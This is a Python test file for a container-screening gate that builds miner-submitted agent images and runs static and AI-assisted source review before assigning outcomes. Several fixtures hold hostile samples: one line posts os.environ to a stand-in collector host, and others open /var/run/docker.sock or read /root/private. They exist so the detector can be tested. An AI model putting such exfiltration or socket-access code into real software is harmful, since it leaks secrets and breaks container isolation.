        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    async def fail_publish(_image: Any) -> None:
        raise RuntimeError("object storage unavailable")

    gate = _gate_with(make_config(), run, tarball=tarball)
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            publish_image=fail_publish,
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "image-upload-failed"
    assert reason_code_class(result.evidence[-1].code) == ReasonCodeClass.OPERATOR_RETRY
    assert "object storage unavailable" in result.detail


async def test_publish_platform_outage_is_fleet_infra(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    async def fail_publish(_image: Any) -> None:
        raise ScreenedImageUploadUnavailable("image upload initiate rejected (502): ")

    gate = _gate_with(make_config(), run, tarball=tarball)
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            publish_image=fail_publish,
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    # Platform retries this code automatically (FLEET_INFRA).
    assert result.evidence[-1].code == "image-upload-platform-unavailable"
    assert reason_code_class(result.evidence[-1].code) == ReasonCodeClass.FLEET_INFRA
    assert "initiate rejected (502)" in result.detail


def _exportable_run(saved_archive: bytes) -> Callable[..., Any]:
    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    return run


@pytest.mark.parametrize("renew", [True, False])
async def test_image_upload_follows_lease_renewals(
    make_config: Callable[..., ScreenerConfig], renew: bool
) -> None:
    """#2988: the upload was bounded by the lease left when it started."""
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(make_config(), _exportable_run(saved_archive), tarball=tarball)
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 600)
    original_export = gate._export_image
    uploads: list[str] = []
    upload_cancelled = False

    async def export_image(*args: Any, **kwargs: Any) -> BuiltImageArtifact:
        exported = await original_export(*args, **kwargs)
        # The upload starts with 0.5s of lease left; heartbeats keep renewing.
        lease.expires_at = loop.time() + 0.5
        return exported

    async def publish(image: BuiltImageArtifact) -> None:
        nonlocal upload_cancelled
        try:
            await asyncio.sleep(0.1)
            if renew:
                lease.renew(loop.time() + 600)
            await asyncio.sleep(0.7 if renew else 30)
        except asyncio.CancelledError:
            upload_cancelled = True
            raise
        uploads.append(image.sha256)

    gate._export_image = export_image  # type: ignore[method-assign]
    async with gate._client:
        result = await asyncio.wait_for(
            gate.screen(
                agent_id=_AGENT,
                attempt_id=_ATTEMPT,
                bench_version=12,
                miner_hotkey=_MINER,
                sha256=hashlib.sha256(tarball).hexdigest(),
                download_url=_URL,
                deadline=lease,
                publish_image=publish,
            ),
            timeout=5,
        )

    if renew:
        assert result.outcome == ScreeningOutcome.PASS
        assert len(uploads) == 1
    else:
        assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
        assert result.evidence[-1].code == "lease-budget-exhausted"
        assert "during image upload" in result.detail
        assert upload_cancelled
        assert uploads == []


@pytest.mark.parametrize("renew", [True, False])
async def test_image_export_follows_lease_renewals(
    make_config: Callable[..., ScreenerConfig], renew: bool
) -> None:
    """#2988: ``docker save`` was capped at the lease left when export began."""
    archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(
        make_config(docker_bin=sys.executable), _ok_run(), tarball=_valid_tar()
    )
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 0.3)

    async def run(args: list[str], **kwargs: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        assert args[:3] == ["image", "save", "--output"]
        code, output = await BuildGate._run(
            gate, ["-c", "import time; time.sleep(0.8)"], **kwargs
        )
        if code == 0:
            Path(args[3]).write_bytes(archive)
        return code, output

    async def renew_lease() -> None:
        await asyncio.sleep(0.1)
        lease.renew(loop.time() + 600)

    gate._run = run  # type: ignore[method-assign]
    renewal = asyncio.create_task(renew_lease()) if renew else None
    try:
        if renew:
            exported = await gate._export_image(
                "sha256:" + "34" * 32,
                image_ref=f"ditto-screen/{_AGENT}:latest",
                deadline=lease,
            )
            os.unlink(exported.path)
        else:
            # An unrenewed lease still stops the export as a lease expiry, not
            # as a host export failure.
            with pytest.raises(gate_module._LeaseDeadlineError):
                await gate._export_image(
                    "sha256:" + "34" * 32,
                    image_ref=f"ditto-screen/{_AGENT}:latest",
                    deadline=lease,
                )
    finally:
        if renewal is not None:
            await renewal
        await gate._client.aclose()


async def test_image_export_timeout_tie_with_expired_lease_raises_lease_error(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """Generic timeout output with an expired lease still classifies as lease expiry."""
    archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 60.0)

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        assert args[:3] == ["image", "save", "--output"]
        # Simulate the fixed 600s export timeout winning the tie as the lease expires.
        lease.expires_at = loop.time() - 0.1
        return 124, "[timeout after 600s]"

    gate._run = run  # type: ignore[method-assign]
    async with gate._client:
        with pytest.raises(gate_module._LeaseDeadlineError):
            await gate._export_image(
                "sha256:" + "34" * 32,
                image_ref=f"ditto-screen/{_AGENT}:latest",
                deadline=lease,
            )


async def test_health_wait_is_bounded_by_wall_clock_time(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """#2988: a hung /health held the slot for probe time on top of ``timeout``."""
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    call_timeouts: list[float] = []

    async def hung_request(
        _container: str, _url: str, *, timeout: float
    ) -> tuple[int, str]:
        call_timeouts.append(timeout)
        await asyncio.sleep(timeout)
        return 1, "transport request failed"

    async def hung_inspect(
        _args: list[str], *, timeout: float, **_: Any
    ) -> tuple[int, str]:
        call_timeouts.append(timeout)
        await asyncio.sleep(timeout)
        return 124, f"[timeout after {timeout:g}s]"

    gate._request_from_sidecar = hung_request  # type: ignore[method-assign]
    gate._run = hung_inspect  # type: ignore[method-assign]
    loop = asyncio.get_running_loop()
    started = loop.time()
    async with gate._client:
        healthy, detail = await asyncio.wait_for(
            gate._wait_healthy(
                "http://harness:8080",
                probe_container="gateway",
                harness_container="harness",
                timeout=0.3,
            ),
            timeout=5,
        )
    elapsed = loop.time() - started
    assert not healthy
    assert detail.startswith("/health never healthy within 0.3s")
    assert elapsed < 0.6
    assert call_timeouts and max(call_timeouts) <= 0.3


async def test_health_wait_cuts_a_request_that_outlives_its_timeout(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """httpx timeouts apply per phase, so the wait owns the wall-clock bound."""

    async def hang(_request: httpx.Request) -> httpx.Response:
        await asyncio.sleep(30)
        return httpx.Response(200)

    async with httpx.AsyncClient(transport=httpx.MockTransport(hang)) as client:
        gate = BuildGate(
            make_config(),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        healthy, detail = await asyncio.wait_for(
            gate._wait_healthy("http://harness:8080", timeout=0.3), timeout=5
        )
    assert not healthy
    assert "never healthy within 0.3s" in detail


def test_image_binding_flags_prebuilt_entrypoint_without_build() -> None:
    prebuilt = (
        "FROM debian:bookworm-slim\n"
        "COPY agent /usr/local/bin/agent\n"
        'ENTRYPOINT ["/usr/local/bin/agent"]\n'
    )
    advisory = image_binding_advisory(prebuilt)
    assert advisory is not None
    # Advisory wording, not a contract rejection: the heuristic routes to
    # operator review because text matching cannot prove provenance.
    assert "error[" not in advisory
    assert "may not be the reviewed source" in advisory


def test_image_binding_allows_interpreted_source_without_compile_step() -> None:
    python = 'FROM python:3.12-alpine\nCOPY app.py /app.py\nCMD ["python", "/app.py"]\n'
    assert image_binding_advisory(python) is None


async def test_default_v6_builds_and_health_checks_without_run(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert result.manifest_digest == CORE_ONLY_MANIFEST.digest
    assert any("http://harness:8080/health" in arg for call in calls for arg in call)
    assert not any("http://harness:8080/run" in arg for call in calls for arg in call)


async def test_canary_execution_uses_separate_docker_names_and_cannot_publish(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    namespace = uuid4()
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            execution_namespace=namespace,
        )

        async def publish(_image: BuiltImageArtifact) -> None:
            raise AssertionError("isolated canary cannot publish")

        with pytest.raises(ValueError, match="isolated execution"):
            await gate.screen(
                agent_id=_AGENT,
                attempt_id=_ATTEMPT,
                bench_version=13,
                miner_hotkey=_MINER,
                sha256=hashlib.sha256(tarball).hexdigest(),
                download_url=_URL,
                execution_namespace=namespace,
                publish_image=publish,
            )

    assert result.outcome == ScreeningOutcome.PASS
    assert any(namespace.hex in arg for call in calls for arg in call)


async def test_archive_receipt_follows_verified_contract_only(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    recorded: list[str] = []

    async def record() -> None:
        recorded.append("archive_sha")

    async with gate._client:
        await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            record_archive_verification=record,
        )
        await _screen(gate, "00" * 32, record_archive_verification=record)
    assert recorded == ["archive_sha"]


async def test_mechanical_lane_rejects_v2_reachable_causal_match(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), build_only=True
        )

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.reason_code == "static-malicious-source"
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert "app.py:" in result.detail


async def test_static_preflight_v2_enforce_reviews_unresolved_v1_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM rust:bookworm\nCOPY . .\nRUN cargo build --release\n",
            "Cargo.toml": b'[package]\nname="app"\nversion="0.1.0"\n',
            "src/main.rs": b'include!(env!("GENERATED_SOURCE"));\nfn main() {}\n',
            "generated/payload.rs": b'let path = "/root/private";\nread(path);\n',
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert result.finding is not None
    assert result.finding["prompt_revision"] == "static-malicious-preflight-v1"


async def test_static_preflight_audit_failure_is_explicit_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    destination = tmp_path / "must-not-change"
    destination.write_text("unchanged\n")
    audit_path = tmp_path / "static-preflight.jsonl"
    audit_path.symlink_to(destination)
    tarball = _valid_tar(
        **{
            "src/main.rs": (
                b'let endpoint = "/var/run/docker.sock";\n'
                b"connect_control_socket(endpoint);\n"
            )
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(
            static_preflight_v2_mode="shadow",
            static_preflight_audit_file=str(audit_path),
        ),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert [evidence.code for evidence in result.evidence] == [
        "static-preflight-audit-failed"
    ]
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert destination.read_text() == "unchanged\n"


class _SafeStaticLeadReviewer:
    def __init__(self) -> None:
        self.resolve_calls = 0
        self.l1_calls = 0

    async def resolve_lead(
        self, *_args: Any, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.resolve_calls += 1
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest="a" * 64,
            categories=("none",),
            clearance_certified=True,
            finding={
                "prompt_revision": "l3-sol-adversarial-critic-v3",
                "risk_level": "low",
                "confidence": 0.99,
                "categories": ["none"],
                "evidence": [],
            },
        )

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self.l1_calls += 1
        raise AssertionError("a cleared static lead must not rerun L1")


class _AdjudicatedStaticLeadReviewer(_SafeStaticLeadReviewer):
    async def resolve_lead(
        self, *_args: Any, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.resolve_calls += 1
        return SourceReviewObservation(
            ok=False,
            risk_level=None,
            finding_digest="b" * 64,
            categories=("cross_user_access",),
            failure_disposition="inconclusive",
            finding={
                "prompt_revision": "l3-sol-adversarial-critic-v3",
                "risk_level": "high",
                "confidence": 0.99,
                "categories": ["cross_user_access"],
                "evidence": [],
            },
            adjudication={
                "decision": "clear",
                "reason": "the observed lead is not reachable on the served path",
            },
        )


@pytest.mark.parametrize("policy_only", [False, True])
async def test_deferred_preflight_reason_survives_post_build_pass(
    make_config: Callable[..., ScreenerConfig], policy_only: bool
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )

    class ExhaustedReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *_args: Any, **_kwargs: Any
        ) -> SourceReviewObservation:
            return SourceReviewObservation(
                ok=False,
                risk_level=None,
                finding_digest=None,
                categories=(),
                error_code="source-review-step-budget-exhausted",
                failure_disposition="pass_inconclusive",
                review_audit={"stage": "l1", "steps_used": 20},
            )

    gate = _gate_with(make_config(), _ok_run([]), tarball=tarball)
    gate._source_reviewer = ExhaustedReviewer()  # type: ignore[assignment]

    async def post_build_pass(
        context: PolicyContext, **_kwargs: Any
    ) -> ScreeningDecision:
        return core_decision(
            ScreeningOutcome.PASS,
            code="health-ok",
            summary="image passed the health check",
            detail="",
            policy_version=context.policy_version,
        )

    gate._policy.evaluate = post_build_pass  # type: ignore[method-assign]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_only=policy_only
        )
    assert result.outcome == ScreeningOutcome.INCONCLUSIVE
    assert [item.code for item in result.evidence[:2]] == [
        "source-review-step-budget-exhausted",
        "health-ok",
    ]
    if not policy_only:
        assert result.evidence[-1].code == "seed-ack-invalid"
    assert result.reason_code == "source-review-step-budget-exhausted"


async def test_v13_uncertified_static_preflight_low_holds_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )
    calls: list[list[str]] = []

    class UncertifiedReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *_args: Any, **_kwargs: Any
        ) -> SourceReviewObservation:
            cleared = await super().resolve_lead(*_args, **_kwargs)
            return SourceReviewObservation(
                **{**cleared.__dict__, "clearance_certified": False}
            )

    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    gate._source_reviewer = UncertifiedReviewer()  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_version=13
        )
    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.evidence[0].code == "source-review-clearance-unproven"
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_v13_l4_cleared_static_lead_continues_to_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A source L4 clear builds, then holds pending v13 verification."""
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )
    calls: list[list[str]] = []
    reviewer = _AdjudicatedStaticLeadReviewer()
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.adjudication is not None
    assert result.adjudication["decision"] == "clear"
    assert any(
        item.code == "source-review-awaiting-v13-verification"
        for item in result.evidence
    )
    assert result.reason_code == "source-review-awaiting-v13-verification"
    assert reviewer.resolve_calls == 1
    assert reviewer.l1_calls == 0
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_static_preflight_reports_source_review_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """Platform renews ``building`` after these source-review stages."""
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )

    class ProgressReportingReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *args: Any, **kwargs: Any
        ) -> SourceReviewObservation:
            kwargs["progress"](9, 10)
            return await super().resolve_lead(*args, **kwargs)

    stages: list[str] = []
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._source_reviewer = ProgressReportingReviewer()  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            progress=stages.append,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert stages.index("source_review_90") < stages.index("building")


class _StubReviewer:
    """Source-review stand-in that records lifecycle events."""

    def __init__(
        self,
        events: list[str],
        *,
        gate_event: asyncio.Event | None = None,
    ) -> None:
        self._events = events
        self._gate_event = gate_event
        self.cancelled = False

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self._events.append("review_started")
        try:
            if self._gate_event is not None:
                await self._gate_event.wait()
        except asyncio.CancelledError:
            self.cancelled = True
            raise
        self._events.append("review_finished")
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest=None,
            categories=("none",),
            clearance_certified=True,
        )


class _TransportSettlingReviewer(_StubReviewer):
    """A completed L1 ledger which requires a later L4 transport settlement."""

    def __init__(self, events: list[str]) -> None:
        super().__init__(events)
        self.settle_calls = 0

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self._events.append("review_started")
        self._events.append("review_finished")
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest="a" * 64,
            categories=("none",),
            clearance_certified=True,
            notes=(
                {
                    "kind": "observation",
                    "category": "none",
                    "path": "src/main.rs",
                    "line": 1,
                    "summary": "runtime path is model-backed",
                },
            ),
        )

    async def settle_oracle_transport_failure(
        self, observation: SourceReviewObservation, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.settle_calls += 1
        return SourceReviewObservation(
            **{
                **observation.__dict__,
                "adjudication": {
                    "decision": "clear",
                    "reason": "retained notes do not prove a source breach",
                    "model": "z-ai/glm-5.3-flash",
                    "prompt_revision": "adjudicator-v3-policy-v11",
                    "notes_considered": len(observation.notes),
                },
            }
        )


def _review_engine() -> PolicyEngine:
    return PolicyEngine(
        PolicyManifest(
            rotation_id="overlap-test",
            module_specs=({"kind": "agentic_source_review"},),
        ),
        (AgenticSourceReviewModule(module_id="luna-source-review"),),
    )


class _ReceiptRecordingReviewer(_SafeStaticLeadReviewer):
    """Records the claim receipt time each review entry point receives."""

    def __init__(self) -> None:
        super().__init__()
        self.received_at: list[object] = []

    async def resolve_lead(self, *args: Any, **kwargs: Any) -> SourceReviewObservation:
        self.received_at.append(kwargs.get("scored_runtime_evidence_received_at"))
        return await super().resolve_lead(*args, **kwargs)

    async def review(self, *_args: Any, **kwargs: Any) -> SourceReviewObservation:
        self.received_at.append(kwargs.get("scored_runtime_evidence_received_at"))
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest=None,
            categories=("none",),
            clearance_certified=True,
        )


@pytest.mark.parametrize(
    ("lease_attached", "bench_version"), [(True, 13), (False, 13), (False, 12)]
)
async def test_slow_build_does_not_age_out_a_receipt_fresh_v13_lease(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
    lease_attached: bool,
    bench_version: int,
) -> None:
    """Build time counts from the claim, not against the signed lease window.

    A V13 arrival Platform could not attach a lease to is retryable fleet
    infrastructure. Any other arrival without one keeps the inconclusive hold,
    so a per-agent cause never loops through the infrastructure retry.
    """
    received_at = 1_800_000_000
    clock = [float(received_at)]
    monkeypatch.setattr(gate_module.time, "time", lambda: clock[0])
    revision = "a" * 40
    keys = ("DITTOBENCH_MODEL",)
    tarball = _valid_tar()
    sha256 = hashlib.sha256(tarball).hexdigest()
    lease = ScoredRuntimeEvidenceLease(
        attempt_id=_ATTEMPT,
        artifact_sha256=sha256,
        policy_version=13,
        bench_version=13,
        scorer_source_revision=revision,
        release_descriptor_digest="sha256:" + "b" * 64,
        scorer_image_digest="sha256:" + "c" * 64,
        scorer_env_sha256=hashlib.sha256(
            ("scored-runtime-env-v1\n13\n" + revision + "\n" + "\n".join(keys)).encode()
        ).hexdigest(),
        injected_keys=keys,
        validator_count=3,
        observed_at=received_at - 10,
    )
    reviewed: list[str] = []

    class L1:
        async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
            reviewed.append("l1")
            return SourceReviewObservation(
                ok=True,
                risk_level="low",
                finding_digest=None,
                categories=("none",),
                clearance_certified=True,
            )

    class L2:
        _require_signed_runtime_lease = False
        _l3_enabled = False
        _signed_runtime_lease_max_age_seconds = 300
        _model = "openai/gpt-6-sol"
        _max_steps = 1
        _max_input_tokens = 1
        _max_output_tokens = 1
        _max_cost_usd = 1.0
        _timeout_seconds = 60.0

        async def review(self, *_args: Any, **_kwargs: Any) -> L2RunResult:
            reviewed.append("l2")
            return L2RunResult(
                SourceReviewObservation(
                    ok=True,
                    risk_level="low",
                    finding_digest=None,
                    categories=("none",),
                    clearance_certified=True,
                ),
                (),
                (),
                (),
                L2Usage(),
                False,
            )

    ok_run = _ok_run()

    async def slow_build(args: list[str], **kwargs: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            clock[0] += 400
        return await ok_run(args, **kwargs)

    gate = _gate_with(make_config(), slow_build, tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = LayeredSourceReviewAgent(
        l1=L1(),  # type: ignore[arg-type]
        l2=L2(),  # type: ignore[arg-type]
        mode="enforce",
    )

    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=bench_version,
            miner_hotkey=_MINER,
            sha256=sha256,
            download_url=_URL,
            policy_version=13,
            scored_runtime_evidence=lease if lease_attached else None,
            scored_runtime_evidence_received_at=received_at,
        )

    assert clock[0] >= received_at + 400
    held = [
        item.code
        for item in result.evidence
        if item.code == "l2-runtime-evidence-unavailable"
    ]
    if lease_attached:
        assert reviewed == ["l1", "l2"]
        assert result.outcome != ScreeningOutcome.INCONCLUSIVE
        assert held == []
    elif bench_version == 13:
        assert reviewed == []
        assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
        assert held == ["l2-runtime-evidence-unavailable"]
    else:
        # Exactly the pre-existing inconclusive hold, which parks the agent.
        assert reviewed == []
        assert result.outcome == ScreeningOutcome.INCONCLUSIVE
        assert "source-review-inconclusive" in {item.code for item in result.evidence}


async def test_policy_only_rescreen_starts_source_review_without_runtime(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A retained-image rescreen has no health phase to create its L1 task."""
    events: list[str] = []
    docker_calls: list[list[str]] = []
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(docker_calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _StubReviewer(events)  # type: ignore[assignment]

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            policy_only=True,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert events == ["review_started", "review_finished"]
    assert not any(
        call[0] in {"build", "buildx", "run", "exec"} for call in docker_calls
    )


async def test_source_only_fixture_builds_and_reviews_without_serving(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    events: list[str] = []
    docker_calls: list[list[str]] = []
    built_images: list[str] = []
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(docker_calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _StubReviewer(events)  # type: ignore[assignment]

    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            policy_version=13,
            execution_namespace=uuid4(),
            source_only_build=True,
            record_built_image=built_images.append,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert events == ["review_started", "review_finished"]
    assert built_images == ["sha256:" + "34" * 32]
    assert any(call[:2] == ["buildx", "build"] for call in docker_calls)
    assert not any(
        call[0] in {"create", "run", "start", "exec"} for call in docker_calls
    )


async def test_legacy_transport_settlement_preserves_the_court_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._policy = PolicyEngine(
        PolicyManifest(
            rotation_id="legacy-court-settlement",
            module_specs=(
                {"kind": "agentic_source_review"},
                {"kind": "behavioral_oracle"},
            ),
        ),
        (
            AgenticSourceReviewModule(module_id="source-review"),
            BehavioralOracleModule(module_id="oracle"),
        ),
    )
    reviewer = _TransportSettlingReviewer([])
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async def no_response(_container: str, url: str, **_kwargs: Any) -> tuple[int, str]:
        if url.endswith("/health"):
            return 0, ""
        return 24, "transport request failed"

    gate._request_from_sidecar = no_response  # type: ignore[method-assign]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_version=12
        )
    assert result.outcome == ScreeningOutcome.PASS
    assert reviewer.settle_calls == 1
    assert result.adjudication is not None
    assert result.reason_code == "source-review-adjudicated"
    assert "challenge-transport-failure" in [item.code for item in result.evidence]


async def test_progress_callback_failure_does_not_change_screening(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)

    def fail_progress(_stage: str) -> None:
        raise RuntimeError("telemetry unavailable")

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            progress=fail_progress,
        )
    assert result.outcome == ScreeningOutcome.PASS


async def test_unloaded_buildx_result_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def unloaded(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
            return 0, "build completed"
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 1, "Error response from daemon: No such image"
        return 0, ""

    gate = _gate_with(make_config(), unloaded, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    build = next(call for call in calls if call[:2] == ["buildx", "build"])
    assert "--load" in build
